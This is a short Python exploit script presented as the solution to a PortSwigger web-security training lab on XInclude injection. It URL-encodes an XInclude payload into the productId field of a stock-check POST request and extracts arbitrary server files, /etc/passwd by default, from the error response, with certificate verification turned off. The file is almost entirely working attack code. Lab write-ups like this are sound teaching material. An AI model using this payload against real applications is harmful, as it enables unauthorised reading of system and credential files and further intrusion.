#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Discovering vulnerabilities quickly with targeted scanning.

Exploits XInclude injection in the productId parameter of the stock check endpoint
to read arbitrary files from the server.
"""

import argparse
import urllib.parse
import requests
import re


def build_payload(filepath: str) -> str:
    return (
        f'<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
        f'<xi:include href="file://{filepath}" parse="text"/>'
        f'</foo>'
    )


def exploit(lab_host: str, session_cookie: str, filepath: str) -> str:
    url = f"https://{lab_host}/product/stock"
    payload = build_payload(filepath)

    data = f"productId={urllib.parse.quote(payload)}&storeId=1"

    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Cookie": f"session={session_cookie}",
    }

    resp = requests.post(url, data=data, headers=headers, verify=False)

    match = re.search(r'"Invalid product ID: (.*)"', resp.text, re.DOTALL)
    if match:
        return match.group(1)

    return resp.text


def main():
    parser = argparse.ArgumentParser(
        description="XInclude injection — read arbitrary files via stock check endpoint"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("session", help="Session cookie value")
    parser.add_argument("--file", default="/etc/passwd", help="File to read (default: /etc/passwd)")
    args = parser.parse_args()

    print(f"[*] Targeting: {args.lab_host}")
    print(f"[*] Reading: {args.file}")

    result = exploit(args.lab_host, args.session, args.file)
    print(f"\n[+] File contents:\n{result}")


if __name__ == "__main__":
    main()
